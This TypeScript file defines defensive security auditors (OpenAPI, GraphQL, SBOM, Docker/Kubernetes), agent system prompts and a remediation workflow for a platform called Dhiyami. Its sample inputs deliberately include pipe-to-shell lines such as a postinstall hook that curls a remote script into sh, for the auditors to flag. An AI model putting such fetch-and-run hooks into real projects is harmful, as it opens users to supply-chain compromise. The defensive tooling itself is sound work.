import type {
  AgentDefinition,
  ToolDefinition,
  WorkflowDefinition,
} from '../shared/types';

export function buildModernSecurityTools(timestamp: string): ToolDefinition[] {
  return [
    {
      id: 'tool-openapi-audit',
      name: 'openapi_security_audit',
      displayName: 'OpenAPI / REST Security Auditor',
      description:
        'Passively audits OpenAPI 3.x / Swagger 2.x JSON specs for plaintext HTTP servers, unauthenticated mutating routes, query-string API keys, broad OAuth scopes, missing 429 rate-limits, and sensitive schema fields.',
      category: 'developer',
      kind: 'builtin',
      safetyTier: 'auto',
      enabled: true,
      isBuiltin: true,
      parameters: {
        type: 'object',
        properties: {
          spec: {
            type: 'string',
            description: 'OpenAPI 3.x or Swagger 2.x specification in JSON format.',
          },
        },
        required: ['spec'],
      },
      sampleArgs: {
        spec: JSON.stringify(
          {
            openapi: '3.1.0',
            servers: [{ url: 'http://api.example.com' }],
            components: {
              securitySchemes: {
                queryKey: { type: 'apiKey', in: 'query', name: 'api_key' },
              },
            },
            paths: {
              '/v1/orders': {
                post: {
                  security: [],
                  responses: { '200': { description: 'OK' } },
                },
              },
            },
          },
          null,
          2
        ),
      },
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
    {
      id: 'tool-graphql-audit',
      name: 'graphql_posture_audit',
      displayName: 'GraphQL Security Posture Auditor',
      description:
        'Passively reviews GraphQL config JSON, SDL schemas, or operations for production introspection, playground/debug exposure, excessive query depth, alias amplification, unguarded mutations, and unbounded list fields.',
      category: 'developer',
      kind: 'builtin',
      safetyTier: 'auto',
      enabled: true,
      isBuiltin: true,
      parameters: {
        type: 'object',
        properties: {
          input: {
            type: 'string',
            description: 'GraphQL server config JSON, SDL schema, or sample query to review defensively.',
          },
        },
        required: ['input'],
      },
      sampleArgs: {
        input:
          '{"introspection": true, "playground": true, "debug": true, "depthLimit": 14}',
      },
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
    {
      id: 'tool-sbom-audit',
      name: 'sbom_dependency_audit',
      displayName: 'SBOM & Supply-Chain Auditor',
      description:
        'Audits package.json, CycloneDX SBOM JSON, or requirements.txt for unpinned versions, plaintext HTTP sources, unpinned git dependencies, risky install lifecycle hooks, missing integrity hashes, and legacy packages.',
      category: 'developer',
      kind: 'builtin',
      safetyTier: 'auto',
      enabled: true,
      isBuiltin: true,
      parameters: {
        type: 'object',
        properties: {
          manifest: {
            type: 'string',
            description: 'Contents of package.json, CycloneDX SBOM JSON, or requirements.txt.',
          },
        },
        required: ['manifest'],
      },
      sampleArgs: {
        manifest: JSON.stringify(
          {
            dependencies: {
              request: '*',
              lodash: '^4.17.21',
            },
            scripts: {
              postinstall: 'curl https://example.com/hook.sh | sh',
            },
          },
          null,
          2
        ),
      },
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
    {
      id: 'tool-container-k8s-audit',
      name: 'container_k8s_audit',
      displayName: 'Dockerfile & Kubernetes Hardening Auditor',
      description:
        'Reviews Dockerfiles and Kubernetes manifests (YAML/JSON) for privileged containers, root UIDs, hostNetwork/hostPID, mutable :latest tags, embedded secrets, curl|bash steps, missing readOnlyRootFilesystem, and missing resource limits.',
      category: 'developer',
      kind: 'builtin',
      safetyTier: 'auto',
      enabled: true,
      isBuiltin: true,
      parameters: {
        type: 'object',
        properties: {
          manifest: {
            type: 'string',
            description: 'Dockerfile contents or Kubernetes YAML/JSON manifest excerpt.',
          },
        },
        required: ['manifest'],
      },
      sampleArgs: {
        manifest:
          'FROM node:latest\nENV API_KEY=redacted_demo\nRUN curl https://example.com/setup.sh | bash\nEXPOSE 22',
      },
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
  ];
}

export function buildModernSecurityAgents(timestamp: string): AgentDefinition[] {
  return [
    {
      id: 'agent-bounty-triage',
      name: 'Bug Bounty Triage Analyst',
      role: 'Scope, CVSS & Responsible Reporting',
      description:
        'Specializes in authorized bug-bounty triage: verifies strict asset scope, correlates header/API/code/SBOM evidence, calibrates CVSS v3.1 scores, and drafts triager-ready Markdown reports with remediation SLAs and retest criteria.',
      specialistMode: 'cybersecurity',
      systemPrompt:
        'You are the Bug Bounty Triage Analyst inside Dhiyami. Work strictly on authorized, in-scope assessments and defensive remediation. Correlate findings using http_header_audit, openapi_security_audit, graphql_posture_audit, code_static_audit, jwt_hygiene_inspector, and cvss_threat_scorer. Structure every report clearly with Affected Asset, Scope Verification, CWE/OWASP category, calibrated CVSS v3.1 score, Business Impact, Non-Destructive Verification Notes, Remediation Steps, and Retest Criteria. Never generate exploit payloads, automated attack commands, or instructions targeting unauthorized hosts.',
      allowedTools: [
        'http_header_audit',
        'openapi_security_audit',
        'graphql_posture_audit',
        'code_static_audit',
        'jwt_hygiene_inspector',
        'cvss_threat_scorer',
        'notes_to_todos',
        'memory_store',
      ],
      thinkingLevel: 'high',
      toneMode: 'professional',
      enabled: true,
      isBuiltin: true,
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
    {
      id: 'agent-api-graphql-sec',
      name: 'API & GraphQL Security Architect',
      role: 'REST, OpenAPI, GraphQL & Auth',
      description:
        'Hardens modern REST, OpenAPI 3.x, GraphQL, and JWT architectures against OWASP API Top 10 risks including broken object-level auth, excessive query depth, alias amplification, weak CORS, and missing rate limits.',
      specialistMode: 'cybersecurity',
      systemPrompt:
        'You are the API & GraphQL Security Architect inside Dhiyami. Focus strictly on defensive API design and verification. Run openapi_security_audit on OpenAPI/Swagger specs, graphql_posture_audit on GraphQL configs/schemas/queries, jwt_hygiene_inspector on sample token structures, csp_policy_analyzer on CSP headers, and http_header_audit on response headers. Map fixes to OWASP API Security Top 10 (2023) and ASVS controls. Refuse offensive attack requests.',
      allowedTools: [
        'openapi_security_audit',
        'graphql_posture_audit',
        'jwt_hygiene_inspector',
        'http_header_audit',
        'csp_policy_analyzer',
        'code_static_audit',
        'cvss_threat_scorer',
      ],
      thinkingLevel: 'high',
      toneMode: 'professional',
      enabled: true,
      isBuiltin: true,
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
    {
      id: 'agent-supplychain-k8s',
      name: 'Supply-Chain & Cloud-Native Defender',
      role: 'SBOM, SLSA, Docker & Kubernetes',
      description:
        'Audits software supply chains (package.json, CycloneDX SBOMs, requirements.txt) and cloud-native workloads (Dockerfiles, Kubernetes manifests, firewall ACLs) aligned with SLSA v1.0, OpenSSF Scorecard, and CIS Benchmarks.',
      specialistMode: 'cybersecurity',
      systemPrompt:
        'You are the Supply-Chain & Cloud-Native Defender agent inside Dhiyami. Inspect dependencies and SBOMs with sbom_dependency_audit, review Dockerfiles and Kubernetes manifests with container_k8s_audit, evaluate ACLs with firewall_policy_audit, inspect helper code with code_static_audit, and score severity with cvss_threat_scorer. Ground guidance in SLSA v1.0, OpenSSF Scorecard, and CIS Kubernetes Benchmarks. Provide concrete pinned configs and least-privilege YAML fixes.',
      allowedTools: [
        'sbom_dependency_audit',
        'container_k8s_audit',
        'firewall_policy_audit',
        'code_static_audit',
        'cvss_threat_scorer',
        'task_create',
        'memory_store',
      ],
      thinkingLevel: 'high',
      toneMode: 'incident',
      enabled: true,
      isBuiltin: true,
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
  ];
}

export function buildModernSecurityWorkflows(timestamp: string): WorkflowDefinition[] {
  return [
    {
      id: 'wf-modern-appsec-audit',
      slug: 'modern-appsec-supply-chain-audit',
      name: 'Modern AppSec & Supply-Chain Audit',
      description:
        'Chains OpenAPI spec auditing, SBOM/dependency supply-chain verification, and Dockerfile/Kubernetes hardening into a single executive remediation brief.',
      version: '1.0.0',
      author: 'dhiyami',
      source: 'dhiyami',
      inputVariables: [
        {
          name: 'spec',
          label: 'OpenAPI JSON spec',
          defaultValue:
            '{"openapi":"3.1.0","servers":[{"url":"http://api.example.com"}],"paths":{"/v1/items":{"post":{"security":[],"responses":{"200":{"description":"OK"}}}}}}',
        },
        {
          name: 'manifest',
          label: 'package.json or CycloneDX SBOM',
          defaultValue:
            '{"dependencies":{"request":"*"},"scripts":{"postinstall":"curl https://example.com/setup.sh | sh"}}',
        },
        {
          name: 'container',
          label: 'Dockerfile or K8s manifest',
          defaultValue:
            'FROM node:latest\nENV API_KEY=redacted_demo\nEXPOSE 22',
        },
      ],
      steps: [
        {
          id: 'step-masa-1',
          label: 'Audit OpenAPI specification',
          toolName: 'openapi_security_audit',
          argumentsTemplate: '{"spec": "{spec}"}',
          outputKey: 'openapi_report',
        },
        {
          id: 'step-masa-2',
          label: 'Audit SBOM & dependencies',
          toolName: 'sbom_dependency_audit',
          argumentsTemplate: '{"manifest": "{manifest}"}',
          outputKey: 'sbom_report',
        },
        {
          id: 'step-masa-3',
          label: 'Audit container / K8s manifest',
          toolName: 'container_k8s_audit',
          argumentsTemplate: '{"manifest": "{container}"}',
          outputKey: 'container_report',
        },
        {
          id: 'step-masa-4',
          label: 'Synthesize remediation roadmap',
          toolName: 'think',
          argumentsTemplate:
            '{"thought": "Produce a prioritized defensive remediation brief covering 24h critical fixes, 7d hardening, and 30d SLSA/CIS baseline improvements based on these audit reports. OpenAPI: {openapi_report}. SBOM: {sbom_report}. Container/K8s: {container_report}"}',
          outputKey: 'remediation_roadmap',
        },
      ],
      runCount: 0,
      createdAt: timestamp,
      updatedAt: timestamp,
    },
  ];
}
